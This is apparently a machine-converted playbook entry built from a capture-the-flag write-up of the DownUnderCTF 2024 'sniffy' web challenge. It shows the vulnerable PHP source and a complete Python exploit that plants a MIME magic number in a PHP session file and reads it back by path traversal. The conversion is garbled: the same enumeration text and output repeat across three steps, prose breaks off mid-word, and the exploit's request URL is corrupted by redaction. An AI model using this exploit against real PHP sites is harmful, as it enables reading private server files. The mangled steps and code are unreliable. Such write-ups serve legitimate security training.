---
id: challenge-sniffy-d8e563
name: sniffy
description: Solved by: @siunam 58 solves / 223 points Author: @hashkitten Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆ MIME sniffing in PHP session file
category: web
triggers: [sniffy, path_traversal, downunderctf 2024]
tools: [curl, python, file, docker]
artifacts: [.zip]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-27203a31f73f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sniffy

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-27203a31f73f.json` (`TECH-ADFB7098DC1B1918`)
**Source validation:** `imported`

## When to use

- sniffy
- path_traversal
- DownUnderCTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can click on those play button to listen the sounds of kookaburras. If we clicked on one of those play button, it'll send a POST request to /audio.php with parameter f: Also, this web application allows us to switch to a different theme by clicking the top-right corner's button: When we clicked on that button, it'll send a GET request to / with parameter theme: Let's read this web application's source code and see what we can find! In this challenge, we can download a fil

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|18:11:54(HKT)]
└> file sniffy.zip
sniffy.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|18:11:56(HKT)]
└> unzip sniffy.zip
Archive:  sniffy.zip
  inflating: Dockerfile
  inflating: src/audio.php
   creating: src/audio/
  inflating: src/audio/k1.mp3
  inflating: src/audio/k2.mp3
  inflating: src/audio/k3.mp3
   creating: src/css/
  inflating: src/css/style-dark.css
  inflating: src/css/style-light.css
 extracting: src/flag.php
   creating: src/img/
  inflating: src/img/dark.svg
  inflating: src/img/light.svg
  inflating: src/img/play-dark.svg
  inflating: src/img/play-light.svg
  inflating: src/index.php
   creating: src/js/
  inflating: src/js/script.js
```

**Expected:** docker build --pull --rm -f "Dockerfile" -t sniffy:latest "." [...] ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:08:37(HKT)] └> docker run --rm -d -p 80:80/tcp sniffy:latest [...] ... ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:17:54(HKT)] └> curl -v http://localhost/ [...] < HTTP/1.1 200 OK [...] < Set-Cookie: PHPSESSID=lgv40c5u0ctkfmp73rdmq1p6mi; path=/ [...] ... root@c7ef7d0d2975:/var/www/html# cd /tmp root@c7ef7d0d2975:/tmp# ls -lah total 16

### 2. Enumeration (command 2)

Index page: In here, we can click on those play button to listen the sounds of kookaburras. If we clicked on one of those play button, it'll send a POST request to /audio.php with parameter f: Also, this web application allows us to switch to a different theme by clicking the top-right corner's button: When we clicked on that button, it'll send a GET request to / with parameter theme: Let's read this web application's source code and see what we can find! In this challenge, we can download a fil

```bash
<?php

define('FLAG', '<REDACTED_FLAG>');
```

**Expected:** docker build --pull --rm -f "Dockerfile" -t sniffy:latest "." [...] ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:08:37(HKT)] └> docker run --rm -d -p 80:80/tcp sniffy:latest [...] ... ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:17:54(HKT)] └> curl -v http://localhost/ [...] < HTTP/1.1 200 OK [...] < Set-Cookie: PHPSESSID=lgv40c5u0ctkfmp73rdmq1p6mi; path=/ [...] ... root@c7ef7d0d2975:/var/www/html# cd /tmp root@c7ef7d0d2975:/tmp# ls -lah total 16

### 3. Enumeration (command 3)

Index page: In here, we can click on those play button to listen the sounds of kookaburras. If we clicked on one of those play button, it'll send a POST request to /audio.php with parameter f: Also, this web application allows us to switch to a different theme by clicking the top-right corner's button: When we clicked on that button, it'll send a GET request to / with parameter theme: Let's read this web application's source code and see what we can find! In this challenge, we can download a fil

```bash
<?php

$file = 'audio/' . $_GET['f'];

if (!file_exists($file)) {
    http_response_code(404); die;
}

$mime = mime_content_type($file);

if (!$mime || !str_starts_with($mime, 'audio')) {
    http_response_code(403); die;
}

header("Content-Type: $mime");
readfile($file);
```

**Expected:** docker build --pull --rm -f "Dockerfile" -t sniffy:latest "." [...] ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:08:37(HKT)] └> docker run --rm -d -p 80:80/tcp sniffy:latest [...] ... ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:17:54(HKT)] └> curl -v http://localhost/ [...] < HTTP/1.1 200 OK [...] < Set-Cookie: PHPSESSID=lgv40c5u0ctkfmp73rdmq1p6mi; path=/ [...] ... root@c7ef7d0d2975:/var/www/html# cd /tmp root@c7ef7d0d2975:/tmp# ls -lah total 16

### 4. Exploitation

Armed with above information, our exploitation steps are: 1. Append the audio/x-screamtracker-module magic number M.K. at byte number 1080 via GET route / with theme parameter 2. Path traversal to read our session file at /tmp/sess_ via GET route /audio.php with f parameter Let's write a solve script to get the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import re
from threading import Thread

PHP_SESSION_NAME = 'PHPSESSID'
PHP_SESSION_FILE_LOCATION = '/tmp/sess_'
MAGIC_BYTE_NUMBER = 1080
MAGIC_NUMBER = 'M.K.'
PATH_TRAVERSAL = '../../../../../../../'
FLAG_REGEX = re.compile('(DUCTF\{.*?\})')

def appendMagicNumber(baseUrl, offset):
    sessionFilePrefixLength = len('flag|s:7:"<REDACTED_FLAG>";theme|s:1337:"";')
    appendedSessionFileContent = 'A' * (MAGIC_BYTE_NUMBER - sessionFilePrefixLength - offset) 
    appendedSessionFileContent += MAGIC_NUMBER

    themeParameter = f'?theme={appendedSessionFileContent}'
    url = f'{baseUrl}{themeParameter}'
    sessionCookie = requests.get(url).cookies.get(PHP_SESSION_NAME)
    return sessionCookie

def getFlag(baseUrl, sessionCookie, offset):
    fileParameter = f'?f={PATH_TRAVERSAL}{PHP_SESSION_FILE_LOCATION}{sessionCookie}'
    audioUrl = f'{baseUrl}/audio.<REDACTED_FLAG>'
    response = requests.get(audioUrl)
    if response.status_code == 403:
        # print('[-] Our session file MIME type did not starts with "audio"')
        return
    elif response.status_code == 404:
        # print('[-] The session file doesn\'t exist')
        return
    
    flag = re.search(FLAG_REGEX, response.text).group(1)
    print(f'\n[+] We successfully tricked the PHP function MIME type to start with "audio" at offset {offset}!')
    print(f'[+] Here\'s the flag: {flag}')
    exit(0)

def exploit(baseUrl, offset):
    print(f'[*] Trying offset {offset}', end='\r')
    sessionCookie = appendMagicNumber(baseUrl, offset)
    getFlag(baseUrl, sessionCookie, offset)

if __name__ == '__main__':
    # baseUrl = 'http://localhost'
    baseUrl = 'https://web-sniffy-d9920bbcf9df.2024.ductf.dev'

    for offset in range(-50, 50):
        thread = Thread(target=exploit, args=(baseUrl, offset))
        thread.start()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|20:46:51(HKT)] └> python3 solve.py [*] Trying offset 404 [+] We successfully tricked the PHP function MIME type to start with "audio" at offset 44! [+] Here's the flag: <REDACTED_FLAG>

## Placeholders to review

`HKT`, `REDACTED_FLAG`, `PHP_SESSION_NAME`, `PHPSESSID`, `PHP_SESSION_FILE_LOCATION`, `MAGIC_BYTE_NUMBER`, `MAGIC_NUMBER`, `PATH_TRAVERSAL`, `FLAG_REGEX`, `DUCTF`, `MIME`, `PHP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
